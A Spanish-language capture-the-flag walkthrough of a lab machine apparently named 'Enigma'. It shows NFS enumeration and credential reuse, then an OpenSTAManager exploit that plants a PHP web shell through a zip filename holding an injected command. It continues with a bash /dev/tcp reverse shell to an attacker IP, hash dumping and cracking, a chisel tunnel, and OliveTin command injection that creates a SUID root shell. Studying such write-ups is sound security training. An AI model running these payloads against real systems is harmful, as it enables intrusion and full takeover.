
---

### Footprinting y scan

10.129.213.162

Primero lo primero, el escaneo inicial para ver los puertos. 

![](/Enigma/Pasted_image_20261123164239.png)


El puerto **111** ejecuta el servicio `rpcbind` (o tambien portmapper). 
Su función es actuar como un directorio: cuando un cliente quiere usar un servicio RPC (como NFS), primero le pregunta a `rpcbind` en qué puerto está escuchando ese servicio. `rpcbind` le responde con el número de puerto dinámico que le ha asignado
El puerto **110** es el estándar para **POP3** (Post Office Protocol version 3). Es un protocolo que se utiliza para **descargar correos electrónicos** desde un servidor. En tu escaneo, el servicio es `Dovecot pop3d`, lo que indica que la máquina tiene un servidor de correo configurado para que los usuarios lean sus mensajes .
Todos esos puertos (`nlockmgr`, `mountd`, `status`, `nfs_acl`) pertenecen al ecosistema de **NFS** (el puerto base es el **2049**, que también está abierto).
Esto es muy valioso porque NFS se usa para compartir carpetas en red, si esta mal configurado podemos montar las carpetas compartidas y acceder a datos que no deberian poder verse. 

Entonces, agregamos el http a /etc/hosts
```bash
echo "10.129.213.162 enigma.htb" | sudo tee -a /etc/hosts
```

### Foothold (acceso inicial)

Ahora vamos a listar los directorios exportados por el servidor NFS
![](/Enigma/Pasted_image_20261123170525.png)

Creamos una carpeta para montar el disco
![](/Enigma/Pasted_image_20261123170610.png)
Y vemos un pdf, veamos que hay 

Conseguimos credenciales. 

![](/Enigma/Pasted_image_20261123171106.png)
Agregamos la URL a nuestro /etc/hosts de nuevo y entramos al servicio de correos
![](/Enigma/Pasted_image_20261123171528.png)

Tenemos un posible usuario sarah con su correo tambien. Voy a tratar de entrar a su cuenta con la misma contrasena por si no la cambio.
Efectivamente, pudimos ingresar a su cuenta y tenemos mas credenciales y una URL nueva
Agregamos la URL a /etc/hosts OTRA VEZ

![](/Enigma/Pasted_image_20261123172340.png)

Ne3s4rtars78s

En openstamanager vemos la version que es vulnerable a un par de cositas... 

![](/Enigma/Pasted_image_20261123173237.png)
![](/Enigma/Pasted_image_20261123173403.png)

El que nos interesa es el **CVE-2025-69212** para obtener un RCE 
https://github.com/advisories/GHSA-25fp-8w8p-mx36
Aca pueden leer sobre este CVE 
Creo un script en python para practicar y automatizar un poco xd
```python
import zipfile

cmd = "cd files && echo '<?php system($_GET[\"c\"]); ?>' > SHELL.php"


malicious_filename = f'invoice.p7m";{cmd};echo ".p7m'


with zipfile.ZipFile('exploit.zip', 'w') as zf:
    zf.writestr(malicious_filename, b"DUMMY_P7M_CONTENT")
```

![](/Enigma/Pasted_image_20261123175155.png)
Subimos el archivo en  Sales > Sales invoices > "Importazione FE" 
![](/Enigma/Pasted_image_20261123175328.png)
Hacemos un curl con un comando y tenemos RCE
Ahora tenemos que obtener una reverse shell. 
Ponemos en escucha nc y mandamos otro curl que nos genere la rs

```bash
curl -G "http://support_001.enigma.htb/files/SHELL.php" --data-urlencode "c=bash -c 'bash -i >& /dev/tcp/10.10.15.197/4444 0>&1'"
```
![](/Enigma/Pasted_image_20261123175530.png)
Ya tenemos shell, a investigar
En /home tenemos mas usuarios
![](/Enigma/Pasted_image_20261202120325.png)

Buscamos archivos que contengan config, db, settings. 
En openSTAManager  suele estar en config.inc.php
```bash
find /var/www -type f \( -name "config*.php" -o -name "*.inc.php" -o -name "*.env" -o -name "settings*.php" \) 2>/dev/null
```

Encontramos credenciales de la db 
![](/Enigma/Pasted_image_20261202120701.png)

Nos conectamos a la db y extramoes el usuario 
```bash
mysql -u brollin -p'Fri3nds@9099' openstamanager -e "SELECT username, password FROM zz_users;"
```

```
username password 
admin $2y$10$rTJVUNyGGKPlhw2cFdf5AeDHVMhnIChddcHx2XxVLMQS2KsuSz4Pu
haris $2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC
```

Guardamos el hash y dsp lo crackeamos
```bash 
hashcat -m 3200 hash.txt /tu/wordlist/rockyou.txt
```
Y tenemos la pass para haris
$2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC:bestfriends

Desde la reverse shell cambiamos de usuario a haris, pero primero necesitamos una TTY estable
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
su haris
```

![](/Enigma/Pasted_image_20261202122704.png)

### PrivEsc 

Tenemos que hacer escalada de privilegios, vamos a ver los SUID, crontab, servicios internos y puertos, etc

![](/Enigma/Pasted_image_20261202123243.png)

Me llama la atencion el 1337 
El **`127.0.0.1:3306` es para (MySQL)** 
**`127.0.0.1:33060` es para (MySQL X Protocol)**
**`127.0.0.1:25` es para (SMTP / Postfix)**
**`127.0.0.1:1337` (OliveTin)**

```bash
ps aux | grep -i olivetin 
root 1500 0.0 0.3 1238992 15196 ? Ssl 14:56 0:00 /usr/local/bin/OliveTin 
haris 2314 0.0 0.0 7032 2532 pts/0 S+ 15:35 0:00 grep --color=auto -i olivetin
```
Vemos la configuracion de OliveTin
```bash
cat /etc/OliveTin/config.yaml
```
Encuentro algo interesante: 
```txt
# Actions are commands that are executed by OliveTin, and normally show up as
# buttons on the WebUI.

# When you want to prompt users for input, that is when you should use 
# `arguments` - this presents a popup dialog and asks for argument values. 
# 
# Docs: https://docs.olivetin.app/action_examples/ping.html
ping {{ host }} -c {{ count }}

```

Entonces
Buscamos **Variables entre llaves dobles (`{{ ... }}`)**: Estas son las entradas que, como usuario de la interfaz web, podemos controlar.

![](/Enigma/Pasted_image_20261202125158.png)

Cuales la vulnerabilidad aca
- **La variable `{{ db_pass }}`**: Es un parámetro que como usuario de la interfaz web de OliveTin, se puede controlar. Puedes escribir lo que quieras en ese campo.
- **Las comillas simples (`'`):** La contraseña esta encerrada entre comillas simples (`-p'...'`). En Bash, las comillas simples hacen que todo lo que está dentro se trate como texto literal.
- **El fallo**: OliveTin no escapa ni sanitiza las comillas simples que introducimos. Si envias una comilla simple en el campo `db_pass`, esta **cierra** la comilla simple que abrió el servidor. Todo lo que se escriba después de esa comilla va a ser interpretado por el sistema operativo como un comando nuevo, ejecutado con los privilegios de root (porque OliveTin corre como root).

O sea que el payload que vamos a enviar en el campo `db_pass` tiene una estructura asi
```bash
' ; [comando] ; echo '
```

- `'` : Cierra la comilla original.
- `;` : Separa el comando original de tu comando.
- `[comando]` : El comando que queremos ejecutar como root.
- `;` : Separa el comando del siguiente.
- `echo '` : Inicia un comando `echo` con una comilla simple abierta. Esto absorbe el resto de la línea original (`{{ db_name }} > ...`) para que no se ejecute como un comando erróneo y rompa el script.


A partir de aca vamos a necesitar unas cuantas terminales
Una para chisel, otra para un servidor python, y otra para el usuario haris.

Usamos chisel para crear un tunel entre la maquina victima y mi maquina. 

Descargamos chisel en nuestra maquina y le damos permisos de ejecucion
```bash
wget https://github.com/jpillora/chisel/releases/download/v1.9.1/chisel_1.9.1_linux_amd64.gz
gunzip chisel_1.9.1_linux_amd64.gz
chmod +x chisel_1.9.1_linux_amd64
mv chisel..._amd64 chisel
```
Iniciamos el servidor
```bash
./chisel server -p 8000 --reverse
```

Levantamos un servidor web
```bash
python3 -m http.server 8081
```

Y en nuestra shell de la maquina victima lo descargamos
```bash
cd /tmp
wget http://<TU_IP>:8081/chisel -O chisel
chmod +x chisel
```
Ahora lo ejecutamos
```bash
./chisel client <TU_IP>:8000 R:1337:127.0.0.1:1337
```
**`R:1337:127.0.0.1:1337`**: La `R` es de 'reverse'. Abre el puerto **1337** en nuestra maquina y reenvía todo el tráfico que llegue ahí hacia el puerto **1337** de mi `localhost` (maquina victima)

Ahora en nuestra maquina principal abrimos 'http://127.0.0.1:1337'

En actions>backup database
En el campo de _db_pass_ ponemos lo siguiente y le damos a run

```bash
test'; cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash; echo '
```
los otros campos podemos dejarlo como sea. 

![](/Enigma/Pasted_image_20261202132948.png)

- `test'` cierra la comilla simple original y añade un texto basura (`test`).
- `;` termina el comando `mysqldump` (que fallará, pero no importa).
- `cp /bin/bash /tmp/rootbash` copia el binario de bash a un archivo temporal.
- `chmod +s /tmp/rootbash` le da permisos SUID a ese archivo. Esto significa que, cuando lo ejecutes, se ejecutará con los privilegios del propietario (que es **root**).
- `echo '` abre una comilla simple al final para "absorber" el resto del comando original y que no cause errores de sintaxis.

Volvemos a nuestra shell que estamos como haris: 
```bash
ls -la /tmp/rootbash
```
![](/Enigma/Pasted_image_20261202133303.png)

Y ahora solo le agregamos la flag -p para que bash mantenga los privilegios y buscamos la flag
![](/Enigma/Pasted_image_20261202133423.png)
